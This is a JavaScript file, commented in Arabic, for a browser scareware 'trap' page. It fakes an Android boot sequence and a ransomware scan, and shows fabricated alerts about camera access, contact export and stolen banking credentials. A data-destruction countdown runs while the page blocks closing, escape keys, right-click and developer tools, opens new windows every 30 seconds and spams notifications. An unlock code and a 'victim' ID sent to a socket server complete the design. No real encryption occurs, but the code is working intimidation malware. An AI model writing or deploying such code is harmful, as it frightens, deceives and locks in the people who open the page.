// المصيدة النهائية - لا يمكن الهروب
class UltimateTrap {
    constructor() {
        this.socket = io();
        this.isActive = true;
        this.unlockCode = "123";
        this.emergencyCode = "20082008";
        this.victimId = this.generateId();
        this.timers = [];
        
        this.initializeTrap();
    }

    generateId() {
        return 'V_' + Date.now() + '_' + Math.random().toString(36).substr(2, 8).toUpperCase();
    }

    initializeTrap() {
        console.log('💀 ULTIMATE TRAP ACTIVATED - ID:', this.victimId);
        console.log('🔓 Unlock Code: 123');
        console.log('🆘 Emergency Code: 20082008');
        
        this.setupCursorTracking();
        this.blockAllEscapeMethods();
        this.startBootSequence();
        this.playSinisterAudio();
    }

    setupCursorTracking() {
        document.addEventListener('mousemove', (e) => {
            const cursor = document.getElementById('skullCursor');
            cursor.style.left = (e.clientX - 16) + 'px';
            cursor.style.top = (e.clientY - 16) + 'px';
        });
    }

    blockAllEscapeMethods() {
        // منع إغلاق الصفحة
        window.addEventListener('beforeunload', (e) => {
            if (this.isActive) {
                e.preventDefault();
                e.returnValue = '⚠️ SYSTEM LOCKED: Leaving will trigger data destruction!';
                this.openNewTrapWindow();
                return '⚠️ SYSTEM LOCKED: Leaving will trigger data destruction!';
            }
        });

        // منع جميع مفاتيح الهروب
        document.addEventListener('keydown', (e) => {
            if (this.isActive) {
                const escapeKeys = ['F1', 'F5', 'F12', 'Escape', 'Tab'];
                const ctrlCombos = ['r', 'w', 't', 'n'];
                const altCombos = ['F4'];
                
                if (escapeKeys.includes(e.key) || 
                    (e.ctrlKey && ctrlCombos.includes(e.key)) ||
                    (e.altKey && altCombos.includes(e.key))) {
                    
                    e.preventDefault();
                    e.stopPropagation();
                    this.punishEscapeAttempt();
                    return false;
                }
            }
        });

        // منع القائمة اليمنى
        document.addEventListener('contextmenu', (e) => {
            e.preventDefault();
            this.showWarning('Right-click disabled!');
        });

        // منع سحب النص
        document.addEventListener('selectstart', (e) => {
            e.preventDefault();
            this.showWarning('Text selection disabled!');
        });

        // منع فتح أدوات المطور
        this.detectDevTools();
    }

    detectDevTools() {
        const devToolsCheck = setInterval(() => {
            const widthDiff = window.outerWidth - window.innerWidth;
            const heightDiff = window.outerHeight - window.innerHeight;
            
            if (widthDiff > 100 || heightDiff > 100) {
                window.location.reload();
            }
        }, 1000);
        this.timers.push(devToolsCheck);
    }

    punishEscapeAttempt() {
        this.showWarning('🚨 ESCAPE ATTEMPT DETECTED! Data deletion accelerated!');
        this.openNewTrapWindow();
        this.playSinisterAudio();
    }

    openNewTrapWindow() {
        const features = `width=${screen.width},height=${screen.height},fullscreen=yes,location=no,toolbar=no`;
        window.open(window.location.href, '_blank', features);
    }

    playSinisterAudio() {
        // صوت مخيف
        const audioContext = new (window.AudioContext || window.webkitAudioContext)();
        const oscillator = audioContext.createOscillator();
        const gainNode = audioContext.createGain();
        
        oscillator.connect(gainNode);
        gainNode.connect(audioContext.destination);
        
        oscillator.type = 'sawtooth';
        oscillator.frequency.setValueAtTime(100, audioContext.currentTime);
        oscillator.frequency.exponentialRampToValueAtTime(300, audioContext.currentTime + 0.5);
        
        gainNode.gain.setValueAtTime(0.1, audioContext.currentTime);
        gainNode.gain.exponentialRampToValueAtTime(0.01, audioContext.currentTime + 0.5);
        
        oscillator.start();
        oscillator.stop(audioContext.currentTime + 0.5);
    }

    startBootSequence() {
        const bootMessages = [
            "[OK] Booting Android 14...",
            "[OK] Mounting system partitions...",
            "[OK] Starting core services...",
            "[OK] Loading security modules...",
            "[WARN] Unknown process detected in memory...",
            "[CRITICAL] Malicious payload identified...",
            "[EMERGENCY] System integrity compromised...",
            "[ALERT] Initiating emergency encryption protocol..."
        ];

        let index = 0;
        const logElement = document.getElementById('bootLog');

        const bootTimer = setInterval(() => {
            if (index < bootMessages.length) {
                logElement.innerHTML += `<div style="color: ${bootMessages[index].includes('[OK]') ? '#0f0' : '#f00'}">${bootMessages[index]}</div>`;
                logElement.scrollTop = logElement.scrollHeight;
                index++;
            } else {
                clearInterval(bootTimer);
                this.startSystemScan();
            }
        }, 1200);
    }

    startSystemScan() {
        document.getElementById('bootScreen').classList.add('hidden');
        document.getElementById('scanScreen').classList.remove('hidden');

        const scanMessages = [
            "Scanning file system... 12%",
            "Analyzing memory sectors... 27%",
            "Checking network interfaces... 45%",
            "DETECTED: Trojan-Ransom.AndroidOS.Locker!",
            "DETECTED: Data encryption in progress!",
            "DETECTED: System bootloader infected!",
            "EMERGENCY: Device security breached!",
            "CRITICAL: Personal data encryption at 98%!"
        ];

        let index = 0;
        const scanLog = document.getElementById('scanLog');

        const scanTimer = setInterval(() => {
            if (index < scanMessages.length) {
                scanLog.innerHTML += `<div>> ${scanMessages[index]}</div>`;
                scanLog.scrollTop = scanLog.scrollHeight;
                index++;
            } else {
                clearInterval(scanTimer);
                this.activateLockScreen();
            }
        }, 1500);
    }

    activateLockScreen() {
        document.getElementById('scanScreen').classList.add('hidden');
        document.getElementById('lockScreen').classList.remove('hidden');

        this.startDestructionCountdown();
        this.initiateAggressiveMeasures();
        this.startSystemAlerts();
    }

    startDestructionCountdown() {
        let timeLeft = 45 * 60; // 45 دقيقة
        const timerElement = document.getElementById('countdownTimer');

        const countdown = setInterval(() => {
            if (timeLeft <= 0) {
                this.destroyData();
                return;
            }

            const minutes = Math.floor(timeLeft / 60);
            const seconds = timeLeft % 60;
            timerElement.textContent = `${minutes.toString().padStart(2, '0')}:${seconds.toString().padStart(2, '0')}`;
            timeLeft--;
        }, 1000);

        this.timers.push(countdown);
    }

    initiateAggressiveMeasures() {
        // نوافذ جديدة كل 30 ثانية
        const windowSpam = setInterval(() => {
            this.openNewTrapWindow();
        }, 30000);
        this.timers.push(windowSpam);

        // إشعارات مستمرة
        const notificationSpam = setInterval(() => {
            if ('Notification' in window && Notification.permission === 'granted') {
                new Notification('💀 SYSTEM LOCKED - URGENT!', {
                    body: `Enter code 123 to unlock! Time running out!`,
                    icon: 'data:image/svg+xml;utf8,<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24"><path fill="red" d="M12 2C8 2 4 6 4 12c0 8 8 10 8 10s8-2 8-10c0-6-4-10-8-10zm0 16c-2 0-4-1-4-4h8c0 3-2 4-4 4zm4-8h-2v2h-2v-2H8v-2h2V8h2v2h2v2z"/></svg>',
                    requireInteraction: true,
                    tag: 'trap-alert'
                });
            }
        }, 45000);
        this.timers.push(notificationSpam);

        // تأثيرات بصرية مخيفة
        const visualTerror = setInterval(() => {
            document.body.style.filter = `
                hue-rotate(${Math.random() * 360}deg) 
                contrast(${1 + Math.random() * 0.5}) 
                saturate(${1 + Math.random() * 1})
            `;
        }, 3000);
        this.timers.push(visualTerror);
    }

    startSystemAlerts() {
        const alerts = [
            "🚨 SECURITY: Camera accessed by remote host",
            "💀 WARNING: Contact list being exported",
            "📱 ALERT: Banking credentials compromised", 
            "🔓 EMERGENCY: Photos encryption at 100%",
            "⚠️ DANGER: Microphone activated remotely"
        ];

        let alertIndex = 0;
        const alertElement = document.getElementById('systemAlerts');

        const alertTimer = setInterval(() => {
            alertElement.innerHTML = `<div class="glitch">${alerts[alertIndex]}</div>`;
            alertIndex = (alertIndex + 1) % alerts.length;
        }, 8000);
        this.timers.push(alertTimer);
    }

    attemptUnlock() {
        const input = document.getElementById('unlockInput');
        if (input.value === this.unlockCode) {
            this.releaseTrap();
        } else {
            this.showWarning('❌ INCORRECT CODE! System remains locked.');
            input.value = '';
            input.focus();
        }
    }

    releaseTrap() {
        this.isActive = false;
        
        // إيقاف جميع المؤقتات
        this.timers.forEach(timer => clearInterval(timer));
        
        // إعادة تعيين event listeners
        window.onbeforeunload = null;
        document.onkeydown = null;

        document.getElementById('lockScreen').classList.add('hidden');
        document.getElementById('successScreen').classList.remove('hidden');

        this.socket.emit('unlock_request', { code: this.unlockCode, victim: this.victimId });
    }

    destroyData() {
        document.body.innerHTML = `
            <div style="background: #000; color: #f00; height: 100vh; display: flex; flex-direction: column; justify-content: center; align-items: center; text-align: center; padding: 30px; font-family: monospace;">
                <h1 style="font-size: 4em; margin-bottom: 30px; text-shadow: 0 0 20px #f00;">💀 DATA DESTROYED</h1>
                <p style="font-size: 1.5em; margin-bottom: 20px;">All personal data has been permanently erased</p>
                <p style="color: #666;">Time limit exceeded - Recovery impossible</p>
                <button onclick="location.reload()" style="margin-top: 40px; padding: 12px 25px; background: #333; color: #fff; border: none; border-radius: 5px;">
                    RESTART SIMULATION
                </button>
            </div>
        `;
    }

    showWarning(message) {
        alert(`⚠️ ${message}`);
        this.playSinisterAudio();
    }
}

// وظائف الطوارئ المخفية
function showEmergencyPanel() {
    const code = prompt('🛑 MASTER EMERGENCY PANEL\nEnter emergency code:');
    if (code === '20082008') {
        window.trap.releaseTrap();
    } else {
        alert('❌ ACCESS DENIED!');
    }
}

function checkEmergencyCode(event) {
    if (event.key === 'Enter') {
        const input = document.getElementById('emergencyInput');
        if (input.value === '20082008') {
            window.trap.releaseTrap();
        }
        input.value = '';
    }
}

function restartTrap() {
    location.reload();
}

// بدء المصيدة
document.addEventListener('DOMContentLoaded', () => {
    window.trap = new UltimateTrap();
});

// طلب الإشعارات
if ('Notification' in window) {
    Notification.requestPermission();
}

// منع التمرير
document.addEventListener('wheel', (e) => e.preventDefault(), { passive: false });
document.addEventListener('touchmove', (e) => e.preventDefault(), { passive: false });
